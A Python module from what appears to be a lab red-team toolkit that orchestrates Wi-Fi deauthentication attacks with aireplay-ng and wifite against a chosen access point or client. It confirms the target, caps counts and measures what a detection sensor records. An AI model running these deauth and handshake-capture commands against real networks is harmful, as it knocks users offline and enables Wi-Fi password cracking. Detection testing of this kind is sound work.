"""Engagement orchestrator — the operator-facing offensive loop (the "shine").

``ops engage`` runs one engagement end to end against a single target: resolve the
target's SSID for an informed confirmation, warn + confirm, then pin the sensor, run
the attack in the chosen mode, read the Overwatch verdict, and record the result.
It turns the manual pin -> fire -> dwell -> assess -> release dance into one command.

Targeting mirrors ``aireplay-ng``'s ``-a`` / ``-c`` (docs/ENGAGEMENT-LAYER.md D4):
  * ``--bssid`` or ``--ssid`` = select one AP radio (aireplay ``-a``). An SSID that
    maps to multiple radios requires an explicit operator choice.
  * ``--client`` = one specific client/endpoint on it (aireplay ``-c``). Directed shot.
  * ``--broadcast`` = the whole network's clients (aireplay with ``-a`` alone). Higher
    collateral, flagged loudly in the confirm. You pick exactly one of client/broadcast;
    a broadcast is never reached by simply omitting the client.

Modes (the operator's choice per run — D2):
  * ``auto``     — Red fires the deauth itself (``aireplay-ng``) between the pin and the
                   assess. Precise and countable.
  * ``manual``   — Red pins, dwells and assesses; the operator fires in between (Red
                   waits). Keeps the trigger in the operator's hands.
  * ``playbook`` — Red writes a Ragnar wireless playbook for the engagement and fires
                   nothing (the engine's allowlist has wifite, not aireplay).

Safety (D4): warn + confirm, informed by the SSID. No network names or observed
network identifiers are hard-coded into Red. The confirm resolves the target BSSID to
its broadcast SSID (from the bridge's learned APs) and shows it, so the operator can
recognize an unintended target by its familiar name. A client MAC (or an explicit
broadcast) is required and the deauth count is capped.

Stdlib only. Frame injection shells out to ``aireplay-ng`` as an argv list (never a
shell), mirroring the Ulfberht engine's "argv, never shell" rule. ``engage`` must run
with enough privilege to write the focus file and inject frames (root, like ``focus``).
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import time
from typing import Callable, List, Optional

from .engagement import ActiveEngagement
from . import reader, wireless

APS_FILE = "/var/lib/heimdallr/aps.json"
BROADCAST = "ff:ff:ff:ff:ff:ff"

DEFAULT_IFACE = "wlan1mon"
DEFAULT_COUNT = 10            # bench-proven burst (aireplay --deauth 10); 0 = continuous
MAX_COUNT = 128              # count cap (D4 attack hygiene)
DEFAULT_DWELL_S = 30         # wait after firing for the client to reconnect + harvest to land
DEFAULT_FIRE_SECS = 20       # how long a continuous (count 0) burst runs before it is stopped
DEFAULT_RECORD_DIR = "engagements"   # Red-side engagement log (overridable)
BRIDGE_STATUS_FILE = "/var/lib/heimdallr/status.json"
MIN_SWEEP_BRIDGE = (0, 21, 1)

MODES = ("auto", "manual", "playbook")

_MAC_RE = re.compile(r"^[0-9a-f]{2}(:[0-9a-f]{2}){5}$")


# --------------------------------------------------------------------------- SSID lookup

def _norm_mac(value: object) -> Optional[str]:
    if value in (None, ""):
        return None
    mac = str(value).strip().lower()
    return mac or None


def _bridge_supports_reconnect_scan(path: str = BRIDGE_STATUS_FILE) -> bool:
    """Require the bridge release that implements bounded sweep requests."""
    try:
        with open(path, "r", encoding="utf-8") as fh:
            info = json.load(fh)
        version = info.get("bridge_version")
        match = re.match(r"^(\d+)\.(\d+)\.(\d+)", version) if isinstance(version, str) else None
        return bool(match and tuple(int(part) for part in match.groups()) >= MIN_SWEEP_BRIDGE)
    except (OSError, ValueError, TypeError, AttributeError):
        return False


def _iter_ap_records(data: object):
    """Yield (bssid, ap_dict) from whatever shape ``aps.json`` is in.

    The bridge saves ``ApBook`` as a dict keyed by BSSID; tolerate a wrapping
    ``{"aps": {...}}`` and a plain list of records too, so a format tweak upstream
    doesn't silently break the SSID lookup."""
    if isinstance(data, dict):
        inner = data.get("aps") if isinstance(data.get("aps"), (dict, list)) else data
        if isinstance(inner, dict):
            for bssid, ap in inner.items():
                if isinstance(ap, dict):
                    yield _norm_mac(bssid), ap
        elif isinstance(inner, list):
            for ap in inner:
                if isinstance(ap, dict):
                    yield _norm_mac(ap.get("bssid")), ap
    elif isinstance(data, list):
        for ap in data:
            if isinstance(ap, dict):
                yield _norm_mac(ap.get("bssid")), ap


def resolve_ssid(bssid: str, aps_path: str = APS_FILE) -> Optional[str]:
    """The broadcast SSID the sensor has learned for ``bssid``, or ``None`` if the AP
    is unknown or hidden. Used to show a familiar network name in the confirmation."""
    target = _norm_mac(bssid)
    if not target:
        return None
    try:
        with open(aps_path, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return None
    for mac, ap in _iter_ap_records(data):
        if mac == target:
            ssid = ap.get("ssid")
            return ssid if isinstance(ssid, str) and ssid else None
    return None


def resolve_bssid_target(bssid: str, aps_path: str = APS_FILE) -> Optional[dict]:
    """Look up an observed AP radio by BSSID, including its channel and SSID."""
    target = _norm_mac(bssid)
    if not target or not _MAC_RE.fullmatch(target):
        return None
    try:
        with open(aps_path, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return None
    for mac, ap in _iter_ap_records(data):
        if mac == target:
            return {
                "bssid": target,
                "ssid": ap.get("ssid"),
                "channel": ap.get("ch"),
                "rssi": ap.get("rssi"),
                "last_seen": ap.get("last_seen"),
            }
    return None


def resolve_ssid_targets(ssid: str, aps_path: str = APS_FILE) -> List[dict]:
    """Return AP radios matching an exact observed SSID.

    Multiple radios can advertise the same SSID. Return each radio separately so
    the CLI can require the operator to choose one BSSID/channel rather than silently
    selecting a band or treating one SSID as multiple simultaneous targets.
    """
    if not isinstance(ssid, str) or not ssid:
        raise ValueError("a non-empty SSID is required")
    with open(aps_path, encoding="utf-8") as fh:
        data = json.load(fh)
    found = {}
    for bssid, ap in _iter_ap_records(data):
        if not bssid or not _MAC_RE.fullmatch(bssid) or ap.get("ssid") != ssid:
            continue
        found[bssid] = {
            "bssid": bssid,
            "ssid": ssid,
            "channel": ap.get("ch"),
            "rssi": ap.get("rssi"),
            "last_seen": ap.get("last_seen"),
        }
    return sorted(found.values(), key=lambda ap: (
        ap["channel"] if isinstance(ap["channel"], int) else 999, ap["bssid"]))


# --------------------------------------------------------------------------- validation

def validate(engagement: ActiveEngagement, client: Optional[str], *, mode: str,
             count: int, iface: Optional[str], broadcast: bool = False,
             reconnect_channel: Optional[int] = None, reconnect_scan: bool = False) -> List[str]:
    """Blocking problems with an engagement request, as operator-readable strings.
    Empty list = good to go. These are hygiene checks, not a scope allowlist (D4)."""
    errors: List[str] = []
    if mode not in MODES:
        errors.append("mode must be one of %s" % ", ".join(MODES))
    if not (engagement.engagement_id and reader._EID_RE.match(engagement.engagement_id)):
        errors.append("engagement id must be 1-64 of A-Z a-z 0-9 . _ : -")
    bssid = _norm_mac(engagement.bssid)
    if not bssid or not _MAC_RE.match(bssid):
        errors.append("a target BSSID is required (--bssid, aa:bb:cc:dd:ee:ff)")
    if not reader._valid_channel(engagement.channel):
        errors.append("a valid channel is required (--channel, 1-14 or 32-177)")
    if reconnect_channel is not None and not reader._valid_channel(reconnect_channel):
        errors.append("reconnect channel must be valid (1-14 or 32-177)")
    elif reconnect_channel == engagement.channel:
        errors.append("reconnect channel must differ from the target channel")
    if reconnect_channel is not None and mode != "auto":
        errors.append("--reconnect-channel is only available in auto mode")
    if reconnect_channel is not None and reconnect_scan:
        errors.append("choose --reconnect-channel or --reconnect-scan")
    if reconnect_scan and mode != "auto":
        errors.append("--reconnect-scan is only available in auto mode")
    if (reconnect_scan or reconnect_channel is not None) and count < 2:
        errors.append("cross-radio observation needs a finite count of at least 2")
    if mode != "playbook":
        if broadcast and client:
            errors.append("choose either --client <MAC> or --broadcast, not both")
        elif not broadcast:
            c = _norm_mac(client)
            if not c or not _MAC_RE.match(c):
                errors.append("a target client MAC is required (--client), "
                              "or use --broadcast for the whole network")
            elif c == BROADCAST:
                errors.append("--client must be a specific device; use --broadcast for the whole network")
            elif bssid and c == bssid:
                errors.append("--client must be a client device, not the AP's own BSSID")
    if not isinstance(count, int) or count < 0:
        errors.append("count must be 0 (continuous) or a positive number of bursts")
    elif count > MAX_COUNT:
        errors.append("count %d exceeds the cap of %d bursts" % (count, MAX_COUNT))
    if mode == "auto" and not (iface and iface.strip()):
        errors.append("auto mode needs a monitor interface (--iface, e.g. wlan1mon)")
    return errors


# --------------------------------------------------------------------------- confirm text

def confirmation_text(engagement: ActiveEngagement, ssid: Optional[str], client: Optional[str],
                      *, mode: str, count: int, iface: str, broadcast: bool = False,
                      adapter: Optional[str] = None,
                      reconnect_channel: Optional[int] = None,
                      reconnect_scan: bool = False) -> str:
    """The warn + confirm prompt. The SSID line is the guard: the operator reads the
    familiar network name and aborts if it is a wrong target (D4)."""
    name = ssid if ssid else "(unknown — not yet heard by the sensor)"
    if count == 0:
        attack = "directed deauth, CONTINUOUS until stopped"
    else:
        attack = "deauth x%d" % count
    auto_how = ("auto (prepare %s as monitor; aireplay-ng on %s)" % (adapter, iface)
                if adapter else "auto (aireplay-ng on %s)" % iface)
    how = {"auto": auto_how,
           "manual": "manual (you fire)",
           "playbook": "playbook (Ragnar wireless playbook; nothing fired now)"}[mode]
    lines = [
        "=== ENGAGEMENT %s — confirm before firing ===" % engagement.engagement_id,
        "  target SSID : %s" % name,
        "    ^ confirm this is the intended, authorized target",
        "  target BSSID: %s  (ch %s)" % (engagement.bssid, engagement.channel),
    ]
    if mode != "playbook":
        if broadcast:
            lines.append("  scope       : ALL CLIENTS of this network (BROADCAST) — higher collateral")
        else:
            lines.append("  client      : %s" % (client or "?"))
    lines.append("  attack      : %s" % attack)
    lines.append("  mode        : %s" % how)
    if reconnect_channel is not None:
        lines.append("  sensor      : switch to ch %d after initial burst; remaining deauths continue" % reconnect_channel)
    if reconnect_scan:
        lines.append("  sensor      : sweep other channels after initial burst; scan settings restore at end")
    lines.append("  ! This injects deauth frames. Confirm the SSID above before proceeding.")
    return "\n".join(lines)


# --------------------------------------------------------------------------- attack argv

def aireplay_argv(bssid: str, client: Optional[str], count: int, iface: str,
                  fire_secs: int = DEFAULT_FIRE_SECS, broadcast: bool = False) -> List[str]:
    """The ``aireplay-ng`` command for auto mode, as an argv list (never a shell).
    Directed = ``-a`` + ``-c``; broadcast = ``-a`` alone. A continuous burst (count 0)
    is wrapped in ``timeout`` so it stops on its own."""
    base = ["aireplay-ng", "--deauth", str(count), "-a", bssid]
    if not broadcast and client:
        base += ["-c", client]
    base.append(iface)
    if count == 0:
        return ["timeout", str(int(fire_secs))] + base
    return base


def _run_argv(argv: List[str]) -> int:
    """Run an attack argv; return its exit code. Isolated so tests inject a fake."""
    return subprocess.run(argv, check=False).returncode


# --------------------------------------------------------------------------- playbook mode

def build_playbook(engagement: ActiveEngagement, *, name: Optional[str] = None) -> dict:
    """A Ragnar wireless playbook for this engagement, modelled on the bench playbook.

    Uses ``wifite`` (which IS on the engine's command allowlist; ``aireplay-ng`` is not),
    so it is coarser than auto mode's directed burst: wifite deauths the BSSID's clients
    to capture a handshake, which is what the sensor traces. The engine substitutes
    ``{iface}`` / ``{bssid}`` / ``{channel}`` from the wireless run form."""
    return {
        "id": engagement.engagement_id,
        "name": name or ("Overwatch engagement %s" % engagement.engagement_id),
        "description": ("Generated by heimdallr_ops. LAB/AUTHORIZED ONLY. Deauths the target's "
                        "clients via wifite (allowlist-safe) to force reconnects the Overwatch "
                        "sensor traces. For a clean, countable directed burst, use `ops engage "
                        "--mode auto` from Red's shell instead. Pair with `ops focus/assess` on "
                        "the same BSSID/channel to read the verdict."),
        "wireless": True,
        "steps": [
            {
                "name": "Scoped wifite run (deauths target clients, captures handshake)",
                "phase": "assessment",
                "action": "command",
                "active": True,
                "params": {
                    "tool": "wifite",
                    "args": ["-i", "{iface}", "--bssid", "{bssid}", "-c", "{channel}",
                             "--wpa", "--no-wps", "--kill"],
                    "timeout": 300,
                },
            },
            {"name": "Report", "phase": "reporting", "action": "report"},
        ],
    }


# --------------------------------------------------------------------------- record

def engagement_record(engagement: ActiveEngagement, report: dict, *, mode: str,
                      ssid: Optional[str], client: Optional[str], broadcast: bool, count: int,
                      fired: bool, reconnect_channel: Optional[int] = None,
                      reconnect_scan: bool = False,
                      clock: Callable[[], float] = time.time) -> dict:
    """The structured result Red keeps for its target-intelligence layer (D5)."""
    return {
        "engagement_id": engagement.engagement_id,
        "ts": clock(),
        "mode": mode,
        "target_bssid": engagement.bssid,
        "target_ssid": ssid,
        "channel": engagement.channel,
        "client": client,
        "broadcast": broadcast,
        "count": count,
        "reconnect_channel": reconnect_channel,
        "reconnect_scan": reconnect_scan,
        "fired": fired,
        "verdict": report.get("verdict"),
        "true_count": report.get("true_count"),
        "harvests": report.get("harvests"),
        "report": report,
    }


def write_record(record: dict, record_dir: str = DEFAULT_RECORD_DIR) -> str:
    """Write the engagement record under ``record_dir`` and return its path."""
    os.makedirs(record_dir, exist_ok=True)
    path = os.path.join(record_dir, "%s.json" % record["engagement_id"])
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(record, fh, indent=2)
    os.replace(tmp, path)
    return path


# --------------------------------------------------------------------------- orchestrator

def run_engagement(engagement: ActiveEngagement, client: Optional[str] = None, *,
                   mode: str = "auto", broadcast: bool = False,
                   count: int = DEFAULT_COUNT, iface: str = DEFAULT_IFACE,
                   adapter: Optional[str] = None,
                   reconnect_channel: Optional[int] = None,
                   reconnect_scan: bool = False,
                   bridge_status_path: str = BRIDGE_STATUS_FILE,
                   dwell_s: float = DEFAULT_DWELL_S, fire_secs: int = DEFAULT_FIRE_SECS,
                   assume_yes: bool = False,
                   aps_path: str = APS_FILE, focus_path: str = reader.FOCUS_REQUEST,
                   frames_path: str = reader.FRAMES_LOG, findings_path: str = reader.FINDINGS_LOG,
                   record_dir: str = DEFAULT_RECORD_DIR, playbook_out: Optional[str] = None,
                   confirm: Optional[Callable[[str], bool]] = None,
                   fire: Optional[Callable[[List[str]], int]] = None,
                   prompt_fire: Optional[Callable[..., None]] = None,
                   sleep: Callable[[float], None] = time.sleep,
                   clock: Callable[[], float] = time.time,
                   out: Callable[..., None] = print) -> dict:
    """Run one engagement end to end. Returns a result dict with a ``status`` of
    ``invalid`` / ``aborted`` / ``playbook`` / ``done`` and the relevant fields.

    The seams ``confirm`` / ``fire`` / ``prompt_fire`` / ``sleep`` are injectable so the
    flow is testable without hardware; their defaults do the real thing.
    """
    errors = validate(engagement, client, mode=mode, count=count, iface=iface,
                      broadcast=broadcast, reconnect_channel=reconnect_channel,
                      reconnect_scan=reconnect_scan)
    if errors:
        for e in errors:
            out("error: %s" % e)
        return {"status": "invalid", "errors": errors}

    if mode != "playbook":
        record_path = os.path.join(record_dir, "%s.json" % engagement.engagement_id)
        if os.path.exists(record_path):
            error = "engagement id already has a record (%s); use a new --id for each run" % record_path
            out("error: %s" % error)
            return {"status": "invalid", "errors": [error]}

    ssid = resolve_ssid(engagement.bssid, aps_path)

    if reconnect_scan and not _bridge_supports_reconnect_scan(bridge_status_path):
        error = ("--reconnect-scan requires bridge 0.21.1 or newer; update the bridge and "
                 "confirm its installed version before firing")
        out("error: %s" % error)
        return {"status": "invalid", "errors": [error]}

    # --- playbook mode: emit the playbook, fire nothing ---
    if mode == "playbook":
        pb = build_playbook(engagement)
        path = playbook_out or ("%s.json" % engagement.engagement_id)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(pb, fh, indent=2)
        os.replace(tmp, path)
        out("playbook written: %s" % path)
        out("  run it in the Ulfberht Engagements tab; pair with `ops focus/assess` on %s ch %s."
            % (engagement.bssid, engagement.channel))
        return {"status": "playbook", "playbook_path": path, "ssid": ssid}

    # --- auto / manual: confirm, then fire ---
    out(confirmation_text(engagement, ssid, client, mode=mode, count=count, iface=iface,
                          broadcast=broadcast, adapter=adapter,
                          reconnect_channel=reconnect_channel, reconnect_scan=reconnect_scan))
    approved = True if assume_yes else (confirm or _ask_confirm)(
        "proceed with this engagement? [y/N]: ")
    if not approved:
        out("aborted — nothing fired.")
        return {"status": "aborted", "ssid": ssid}

    monitor_state = None
    if mode == "auto" and adapter:
        try:
            out("preparing %s for monitor mode on channel %s..." % (adapter, engagement.channel))
            monitor_state = wireless.prepare_monitor(adapter, engagement.channel)
            iface = adapter
        except (OSError, RuntimeError) as exc:
            out("interface setup failed: %s" % exc)
            return {"status": "fire-failed", "error": str(exc)}

    fired = False
    fire_failure = None
    run_started_at = None
    focus_requested = False

    def focus_reconnect_channel() -> None:
        if reconnect_channel is None or reconnect_channel == engagement.channel:
            return
        reconnect_focus = ActiveEngagement.from_params(
            engagement.engagement_id, channel=reconnect_channel)
        reader.request_focus(reconnect_focus, path=focus_path)
        out("sensor switched to channel %d to observe the reconnect..." % reconnect_channel)

    def start_reconnect_scan() -> None:
        scan_secs = min(36000, max(10, int(dwell_s) + 60))
        reader.request_sweep(engagement, sweep_s=5, secs=scan_secs, path=focus_path)
        out("sensor began its bounded channel sweep (5 s outside-plan interval)...")

    try:
        reader.request_focus(engagement, path=focus_path)
        focus_requested = True
        if mode == "auto":
            run_started_at = clock()
            if reconnect_channel is not None or reconnect_scan:
                first_count = max(1, count // 3)
                rest_count = count - first_count
                first_argv = aireplay_argv(engagement.bssid, client, first_count,
                                           iface, fire_secs, broadcast)
                out("firing initial burst: %s" % " ".join(first_argv))
                try:
                    rc = (fire or _run_argv)(first_argv)
                except OSError as exc:
                    rc = None
                    fire_failure = str(exc)
                if rc == 0:
                    fired = True
                    if reconnect_scan:
                        start_reconnect_scan()
                    else:
                        focus_reconnect_channel()
                    rest_argv = aireplay_argv(engagement.bssid, client, rest_count,
                                              iface, fire_secs, broadcast)
                    out("firing remaining directed burst: %s" % " ".join(rest_argv))
                    try:
                        rc = (fire or _run_argv)(rest_argv)
                    except OSError as exc:
                        rc = None
                        fire_failure = str(exc)
                else:
                    fire_failure = fire_failure or "attack command exited with status %s" % rc
            else:
                argv = aireplay_argv(engagement.bssid, client, count, iface, fire_secs, broadcast)
                out("firing: %s" % " ".join(argv))
                try:
                    rc = (fire or _run_argv)(argv)
                except OSError as exc:
                    rc = None
                    fire_failure = str(exc)
            if rc != 0:
                if fire_failure is None:
                    fire_failure = "attack command exited with status %s" % rc
                out("fire failed: %s; skipping dwell and assessment." % fire_failure)
                report = {
                    "engagement_id": engagement.engagement_id,
                    "bssid": engagement.bssid,
                    "channel": engagement.channel,
                    "verdict": "fire-error",
                    "fire_returncode": rc,
                    "error": fire_failure,
                }
            else:
                fired = True
                out("attack command succeeded; dwelling %ss for the reconnect..." % int(dwell_s))
                sleep(dwell_s)
                report = reader.assess(engagement, frames_path=frames_path,
                                       findings_path=findings_path, since=run_started_at)
        else:  # manual
            (prompt_fire or _prompt_manual_fire)(engagement, client, count, broadcast)
            fired = True
            run_started_at = clock()
            out("dwelling %ss for the reconnect..." % int(dwell_s))
            sleep(dwell_s)
            report = reader.assess(engagement, frames_path=frames_path,
                                   findings_path=findings_path, since=run_started_at)
    finally:
        try:
            if focus_requested:
                reader.release_focus(focus_path)
        finally:
            if monitor_state is not None:
                try:
                    wireless.restore_monitor(monitor_state)
                    out("restored wireless interface %s to %s%s" % (
                        monitor_state.name, monitor_state.kind,
                        " (up)" if monitor_state.was_up else " (down)"))
                except RuntimeError as exc:
                    out("warning: %s" % exc)

    record = engagement_record(engagement, report, mode=mode, ssid=ssid, client=client,
                               broadcast=broadcast, count=count, fired=fired,
                               reconnect_channel=reconnect_channel,
                               reconnect_scan=reconnect_scan)
    record_path = write_record(record, record_dir)
    out(json.dumps(report, indent=2))
    out("verdict: %s  (recorded: %s)" % (report.get("verdict"), record_path))
    status = "fire-failed" if fire_failure is not None else "done"
    return {"status": status, "report": report, "record_path": record_path, "ssid": ssid}


def _ask_confirm(prompt: str) -> bool:
    try:
        return input(prompt).strip().lower() in ("y", "yes")
    except EOFError:
        return False


def _prompt_manual_fire(engagement: ActiveEngagement, client: Optional[str], count: int,
                        broadcast: bool = False) -> None:
    scope = "ALL clients (broadcast)" if broadcast else ("client %s" % client)
    print("sensor pinned on ch %s. Fire your attack at %s (%s) now, then press Enter..."
          % (engagement.channel, engagement.bssid, scope))
    try:
        input()
    except EOFError:
        pass
